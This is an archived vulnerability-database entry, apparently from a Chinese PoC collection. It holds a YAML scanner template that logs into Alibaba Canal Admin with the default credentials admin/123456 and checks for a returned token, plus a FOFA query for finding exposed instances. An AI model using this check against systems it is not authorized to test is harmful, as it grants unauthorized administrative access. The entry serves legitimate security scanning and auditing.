---
title: 'alibaba-canal-default-password: Alibaba Canal Default Password'
cve: ''
severity: 高危
type: ''
vendor: 阿里云
product: Alibaba Canal Default Password
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/alibaba-canal-default-password.yaml
biupoc_url: https://poc.biu.life/ti/xbwHf3kMlvkE3AZpXijiXnIaO0FZhniXgDgOuMW_CRqpovSpwFjnzgZh_T6_Qr4z4E5q58yfAAEpLSw4-317z3Qz74I3uA
references:
- https://github.com/aetkrad/goby_poc/blob/master/alibaba_canal_default_password.json
- https://stack.chaitin.com/poc/detail/614
- https://cve.imfht.com/poc_detail/f02b59ceb6390c5c285770a10ee8e323caf5f083
- https://github.com/emadshanab/Goby_POC10
- https://www.ddosi.org/afrog/
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://github.com/Elsfa7-110/kenzer-templates
- https://github.com/alibaba/canal/wiki/Canal-Admin-ServerGuide
- https://github.com/alibaba/canal/wiki/QuickStart
---

# alibaba-canal-default-password: Alibaba Canal Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xbwHf3kMlvkE3AZpXijiXnIaO0FZhniXgDgOuMW_CRqpovSpwFjnzgZh_T6_Qr4z4E5q58yfAAEpLSw4-317z3Qz74I3uA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba Canal Default Password
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An Alibaba Canal default login was discovered.fofa: title="Canal Admin"

## PoC

```yaml
id: alibaba-canal-default-password

info:
  name: Alibaba Canal Default Password
  author: jweny
  severity: high
  verified: true
  description: |-
    An Alibaba Canal default login was discovered.
    fofa: title="Canal Admin"
  reference:
    - https://github.com/alibaba/canal/wiki/ClientAdapter
    - https://nvd.nist.gov/vuln/detail/CVE-2025-53833
  tags: alibaba,default-login
  created: 2023/06/24

rules:
  r1:
    request:
      method: POST
      path: /api/v1/user/login
      headers:
        Content-Type: application/json
      body: '{"username":"admin","password":"123456"}'
    expression: response.status == 200 && response.body.bcontains(b"{\"code\":20000,") && response.body.bcontains(b"\"data\":{\"token\"")
expression: r1()
```

独立文件：[`pocs/2025/2025_alibaba-canal-default-password-alibaba-canal-default-password.yaml`](../../pocs/2025/2025_alibaba-canal-default-password-alibaba-canal-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/alibaba-canal-default-password.yaml
- https://github.com/aetkrad/goby_poc/blob/master/alibaba_canal_default_password.json
- https://stack.chaitin.com/poc/detail/614
- https://cve.imfht.com/poc_detail/f02b59ceb6390c5c285770a10ee8e323caf5f083
- https://github.com/emadshanab/Goby_POC10
- https://www.ddosi.org/afrog/
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://github.com/Elsfa7-110/kenzer-templates
- https://github.com/alibaba/canal/wiki/Canal-Admin-ServerGuide
- https://github.com/alibaba/canal/wiki/QuickStart
